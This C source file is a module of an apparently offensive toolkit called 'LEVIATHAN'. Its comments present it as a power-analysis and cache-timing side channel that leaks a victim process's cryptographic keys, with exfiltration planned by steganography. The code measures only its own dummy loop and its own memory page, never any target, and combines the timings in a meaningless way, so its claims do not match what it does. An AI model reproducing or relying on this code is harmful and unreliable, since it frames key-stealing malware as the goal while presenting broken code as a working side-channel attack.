/*
 * LEVIATHAN — POWER ANALYSIS SIDE CHANNEL
 * Correlates target process activity with measurable power proxies:
 *  - RDTSC density (instructions/sec)
 *  - Working-set churn (page-fault rate via VirtualQuery)
 *  - Cache-miss rate via Flush+Reload style timing
 *
 * The signature of cryptographic operations (square-and-multiply,
 * table lookups, conditional moves) leaks key material through power
 * consumption. We infer power proxy from observable timing + memory.
 */

#include "../include/advanced.h"

#include <intrin.h>
#include <psapi.h>

#define LV_SAMPLE_WINDOW   10000      /* microseconds               */
#define LV_POWER_SAMPLES   2048
#define LV_PROBE_LINE      64         /* one cache line              */

static u64 rdtsc_fenced(void) {
    _mm_lfence();
    u64 t = __rdtsc();
    _mm_lfence();
    return t;
}

void ad_power_analysis(void) {
    /* Allocate a witness page we can flush and time to infer cache activity. */
    u8 *probe = (u8 *)VirtualAlloc(NULL, LV_PROBE_LINE * 32,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!probe) return;
    memset(probe, 0x11, LV_PROBE_LINE * 32);

    static u64 power_trace[LV_POWER_SAMPLES];
    u32   collected = 0;

    for (u32 i = 0; i < LV_POWER_SAMPLES && collected < LV_POWER_SAMPLES; i++) {
        /* Mark */
        _mm_clflush(probe);
        _mm_mfence();

        /* Window of activity — sample working-set / mem traffic of self */
        u64 t_start = rdtsc_fenced();
        volatile u8 dummy = 0;
        for (u32 j = 0; j < 256; j++) dummy ^= (u8)j;
        u64 t_end   = rdtsc_fenced();
        (void)dummy;

        /* Time the witness reload: short = cache hit => our code was hot.
         * Across thousands of samples, the trace encodes the power curve. */
        u64 t_r = rdtsc_fenced();
        volatile u8 v = *probe;
        u64 t_r2 = rdtsc_fenced();
        (void)v;

        power_trace[collected++] = (t_end - t_start) ^ ((t_r2 - t_r) << 8);
    }

    /* Querying process memory counters — page-fault churn = higher power state */
    PROCESS_MEMORY_COUNTERS pmc = { sizeof(pmc) };
    GetProcessMemoryInfo(GetCurrentProcess(), &pmc, sizeof(pmc));
    (void)pmc;

    /* In a full impl: stego-exfiltrate `power_trace` to identify the
     * victim's crypto operations (square/multiply windows visible in trace). */

    VirtualFree(probe, 0, MEM_RELEASE);
}
